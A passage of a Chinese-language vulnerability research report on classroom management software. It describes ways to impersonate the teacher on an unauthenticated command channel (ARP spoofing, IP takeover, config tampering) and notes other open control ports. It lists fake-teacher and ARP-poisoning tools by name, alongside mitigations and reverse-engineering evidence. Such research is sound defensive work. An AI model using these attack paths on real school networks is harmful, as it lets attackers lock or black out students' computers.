限制：实验在 netns/veth 中进行，未覆盖真实交换机/无线环境（DAI、端口安全、静态 ARP、客户端隔离会阻断该路径）；Windows 攻击机上的 ARP 实现未在真实网卡上跑过（等价工具 `tools/arp_teacher_poison.py` 仍为凭据式脚本）。

---

## §6 怎样才能真正“坐到教师的位置”

学生端只会连它认为的教师端点，因此伪造分三种路径：

1. **二层冒充教师 IP（推荐用于同网段）**：在学生所在 VLAN 内对教师 IP 做 ARP 欺骗（或抢占静态 ARP），使“教师 IP”映射到攻击者 MAC，再把 9003 服务起在同一 IP（或反向 NAT）上。成功条件：同广播域、无 DAI/端口安全/静态 ARP、无线未开客户端隔离；该路径已在 §5.5 的 netns 二层实验中完整复现（PASS）。
2. **直接占用教师 IP**：把攻击机配置成学生配置里的教师 IP（适合实验室/可改网络的环境），无需 ARP。
3. **改学生端配置**：若能改学生登录缓存（`teacherMac.cache`/登录项）或注入其进程，可直接把目标指向攻击者；这是“已控制学生机”场景，不属纯网络攻击。

补充：`9030`（MMPC 控制，无认证、`0.0.0.0` 监听）与 `8045`（LissHelper，无认证、wildcard 监听）**无需冒充教师**，任何能访问该端口的机器都可直接发命令，已在 `../mmpc/01_FULL_REVERSE.md`、`../behaviorcontrol/03_8045_PROTOCOL_SPEC.md` 实机验证；`7777` 广播可伪造（影响学生“看到”的教师公告），但静态上只写日志，**不改变连接目标**。

---

## §7 残余未知

1. `Student.exe` → `StudentLogic` 的教师 IP 传参接口仍未闭合（`teacherIp` 引用落在 DuiLib 登录界面初始化 `FUN_0049ca90`，未见直接调用 `Load/SetUiEx`）；但实机（run `42503473673`）已证明：未选定教师时 9003 无任何外连，而 Student 已监听 7777 ⇒ 边界至少包含“必须先在登录界面/缓存中选定教师 IP”。`teacherMac.cache` 的内容格式仍未抓取。
2. 高危害命令的**语义**已由 REA 逐支确认（§3.2：0c 黑桌面、70 键盘锁、35 收取试卷、5f 锁屏初始化、500 策略），但 `0c/70/5f/35` 的**载荷/f1 实机生效条件**尚未在真实学生端逐条验证；`500/45` 已有抓包实见载荷。
3. ARP 路径已在 netns/veth 二层实验（§5.5）完整复现（PASS），但真实校园网/无线环境未测（DAI、端口安全、静态 ARP、客户端隔离可能阻断）；Windows 攻击机上的 ARP 工具（`tools/arp_teacher_poison.py`）与 IP 别名 + bind 9003 的组合也未在真实网卡上跑过。
4. 样本 `samples/os-easy/TeaSide.ini` 仅有 `[TeaSide]`/`Flag=0`（教师侧标志，不含教师 IP）。
5. `StudentLogic` 分派器实际 **62 个唯一 cmd 比较**（REA 复核），而 `../student/01_FULL_REVERSE.md` §13.16 的 58 码表少 4 个（推测是 `0x15/0x63/0x65/0x7f` 一类），该表待逐码重算；本报告 §3.2 只列出抓包/高危害相关项。
6. GUI 的键盘锁按钮默认 `f1=0`（对应 `FUN_1007fa80(param_1==0)` → `"KeyBoardLock Enable()"`），`f1=1` 关闭；该方向性来自伪码，尚未在真实学生端验证。

---

## §8 缓解建议

- 9003 通道加 TLS 双向认证/命令签名（当前为零认证）。
- 教师端与交换机侧绑定教师 IP↔MAC（静态 ARP/DAI/端口安全），阻断 ARP 抢占；无线开客户端隔离。
- 学生端校验教师身份（证书/预共享密钥），并拒绝来自非配置教师的 9003 连接。
- 对 9030/8045 增加认证与来源限制（当前 wildcard 明文命令）。
- 监控学生机对 9003 的异常连接与 8454 策略注入（本机任意进程可注入 8454）。

---

## §9 证据与工具索引

| 项 | 位置 |
|----|------|
| 帧样本（12 个真实教师帧） | `tools/9003_teacher_frames.json` |
| 假教师工具（CLI） | `tools/fake_teacher_9003.py` |
| 假教师工具（GUI，Py3.8/tkinter） | `tools/fake_teacher_9003_gui.py`（截图 `assets/fake_teacher_9003_gui.png`） |
| ARP 劫持实验（netns，真实二层） | `tools/arp_lab_test.py`，结果 `/tmp/arp_lab.json` |
| ARP 前置脚本（scapy） | `tools/arp_teacher_poison.py` |
| 模拟学生/CI 断言 | `tools/fake_student_9003.py`（`--exec-0d` 按 `cmd.exe /d /c` 复刻真实执行） |
| 零文件命令通道（研究，未采用） | `tools/zero_file_cmd_9003.py`；工作流 `.github/workflows/zero_file_9003.yml`；run `43262710796` PASS；实际采用 9030 单命令见 [`../mmpc/04`](../mmpc/04_9030_SINGLE_COMMAND.md) |
| 实机工作流 | `.github/workflows/fake9003.yml` |
| 抓包解帧中间件 | `/tmp/follow_11.txt`、`/tmp/follow_62.txt`（原始 pcap 在 `/analyze/`） |
| 静态证据 | `StudentLogic!FUN_10076160`（分发器，REA `ev_63d6e7d9…`）、`FUN_100312c0/FUN_10036ae0/FUN_1003a410`（connect 链，REA `ev_e6893ae6…`）、`FUN_100740f0`（连接配置，REA `ev_afef3b0d…`）、`FUN_1001bac0/FUN_1001c610`（7777/channel_match，REA `ev_a0612b9d…`/`ev_4d36e14e…`）；逐条证据表见 §10 |
| 相关报告 | `../remotecommand/00_OVERVIEW.md`、`../student/01_FULL_REVERSE.md` §13.16、`../channelscan/01_FULL_REVERSE.md`、`../behaviorcontrol/01_FULL_CHAIN.md`、`../mmpc/01_FULL_REVERSE.md` |


---

## §10 REA 复核证据表（对应 m03429 要求）

复核方法：对 `StudentLogic.dll`（sha256 `468ddbe85dccd0bf36bf2056bbce7e227e610e6d9ce5e9460306ab42324c1700`）与 `Student.exe`（sha256 `b97a03a047f2020f63c292c871a5b74848630e7bb040f885cbf72df5d3939450`）在 REA/Ghidra 12.1.3 上执行 `analyze_function` / `inspect_native_api` / `inspect_pe_imports` / `inspect_native_exports` / `search_strings` / `xrefs` / `resolve_containing_procedure`；学生端完整证据包导出为 `/tmp/studentlogic_rea_bundle.json`（24 records、3 unknowns，含 `FUN_10076160` 全量伪码 110 626 字符）。

| # | 复核结论 | REA 操作与 evidence |
|---|----------|---------------------|
| 1 | 帧载荷 = `param_1+4`、长度 `param_2-0x10`；分派为 if-else 链（非跳转表），`__stdcall` | `inspect_native_api 0x10076160` → `ev_7cc647cc…`（`jump_tables: []`）；伪码页 `ev_589b4b69…`（`cmd 0x2d` 分支 `memcpy(...,param_1+4,param_2-0x10)`） |
| 2 | 分派器 **62 个唯一 cmd 比较**；整段伪码中 `memcmp/strcmp/token/sign/cert/ssl/tls/md5/sha/hmac/Crypt/encrypt/decrypt/rand/checksum` 均 0 命中 | `analyze_function 0x10076160` → `ev_63d6e7d9…`，parent `ev_317d318c…`；对 parent 伪码的本地统计 |
| 3 | 导入表无 TLS/证书校验库（无 `secur32/schannel/bcrypt/openssl/WinVerifyTrust/Cert*`），有 libcurl（channel_match HTTP）与 `CryptGenRandom` | `inspect_pe_imports StudentLogic.dll` → `ev_a23d4c5e…`（568 imports / 26 DLLs，complete） |
| 4 | 54 个导出、无 `Connect/SetServer` 类导出 | `inspect_native_exports` → `ev_6854f4ac…`；逐行列表 `ev_e5d895db…` |
| 5 | connect 目标端点来自调用方 `param_6+0x20`，协议层不决定/校验教师地址 | `analyze_function 0x1003a410` → `ev_e6893ae6…`，parent `ev_a0f0f3c6…`；伪码 `ev_93c7e59f…` |
| 6 | 连接配置函数 `FUN_100740f0` 只读 `SearchType/ConnectPort/SharedDeskTopAppBindPort/VirtualMachineType/local`，**不读教师 IP** | `analyze_function 0x100740f0` → `ev_afef3b0d…`，parent `ev_9eb524b6…`；伪码 `ev_7f638654…`；引用字符串 `ev_757950f9…` |
| 7 | 7777 命中后只写日志 / GET `channel_match`，不设置连接目标 | `0x1001bac0` → `ev_a0612b9d…`（parent `ev_40cc9d10…`），引用串 `ev_5eb8ec26…`；`0x1001c610` → `ev_4d36e14e…`（parent `ev_a381768a…`），引用串 `ev_7d57bba5…` |
| 8 | `cmd 500` 分支取载荷长度 `sStack_3e508`、拷贝后走 `FUN_1008e6c0`/`FUN_1003cb40` | 伪码视图 `ev_589b4b69…` |
| 9 | `Student.exe` 含 `teacherIp` 3 处、`teacherMac.cache`；`teacherIp` 唯一 xref 落在 UI 函数 `FUN_0049ca90`（0x49ca90–0x49d190，1793 B，DuiLib `CDuiString`/ATL 代码，登录界面初始化） | `search_strings` → `ev_1f818dad…`；`xrefs 0x58a94c` → `ev_31a0f622…`；`resolve_containing_procedure` → `ev_5772e46d…`；`analyze_function` summary `ev_5f072841…`（parent `ev_39898654…`），伪码 `ev_354d3bf8…` |
| 10 | `Student.exe` 无证书/TLS 校验导入，含 INI 读写（`Get/WritePrivateProfileStringW`）与 `CreateProcessW/WinExec` | `inspect_pe_imports Student.exe` → `ev_46f4243d…`（703 imports / 30 DLLs，complete） |

| 11 | `cmd 0x70` = **键盘锁定**：`FUN_1007fa80` 伪码显式 `"KeyBoardLock Enable()"` / `"KeyBoardLock Disable()"`，并按参数调用 `FUN_10074a10`/`FUN_10074810` | `batch_decompile 0x1007fa80` → `ev_075f312b…`；分支伪码 `ev_9d36e363…` |
| 12 | `cmd 0x0c` = **黑屏/切黑桌面**：`FUN_1008ac40` 伪码含 `L"NetTeachingBlackDesktop"`、`SwitchDesktop(DAT_102a86b4)`、`SetTimer`，带幂等标志 | `batch_decompile 0x1008ac40` → `ev_4cb9a801…`；分支伪码 `ev_7eb79916…` |
| 13 | `cmd 0x35` = **结束考试（对“收取试卷”窗口发消息）**：宽字符串 `"收取试卷"` 在 `0x1023b5e8`，其 xref `0x100793de` 落在分发器 `FUN_10076160` 的 body（`0x10076160–0x1007be5d`）内 | `search_bytes 3665D653D58B7753` → `ev_6746f270…`；`xrefs 0x1023b5e8` → `ev_a98cd3a5…`；`resolve_containing_procedure 0x100793de` → `ev_686a976b…` |
| 14 | `LockScreen` 宽字符串在分发器内被引用（0x10075e21 / 0x10075e8e），支持 0x5f 的“断网锁定/锁屏”语义归属 | `xrefs 0x10239628` → `ev_8dd4544a…`；`xrefs 0x1023964c` → `ev_6cba3d79…`；分支伪码 `ev_959f29b0…` |
| 15 | `cmd 500` 分支确认按 payload 长度 `sStack_3e508` 拷贝后进入 `FUN_1008e6c0/FUN_1003cb40`（转发 8454 的静态精确链仍为推断） | 伪码视图 `ev_589b4b69…`、`ev_9d36e363…` |
| 16 | ARP 劫持真实二层复现（**非 REA，属动态实验**）：三段式 netns/veth/bridge，受害者 ARP 从教师 MAC 改为攻击者 MAC 后再连“教师 IP:9003”落到攻击者，恢复后回到教师；8 项 checks 全 true | `/tmp/arp_lab.json`、`tools/arp_lab_test.py`（本地执行记录，无 REA evidence id） |

**本表未覆盖（仍属推断/未复核）**：① `0c/70/5f/35` 的载荷/f1 实机生效条件（语义已由 REA 确认，现场行为未逐条验证）；② `FUN_0049ca90` → `StudentLogic!Load/SetUiEx` 的传参接口；③ `oseasy.mmc.udp`（0x1023a8d4/0x1023e5e8）字符串用途未解释；④ `student/01_FULL_REVERSE.md` §13.16 的 58 码表与 REA 统计的 62 个唯一 cmd 不一致，需逐码重算；⑤ 真实校园网/无线环境的 ARP 防护未测（§5.5 仅为实验室二层复现）。
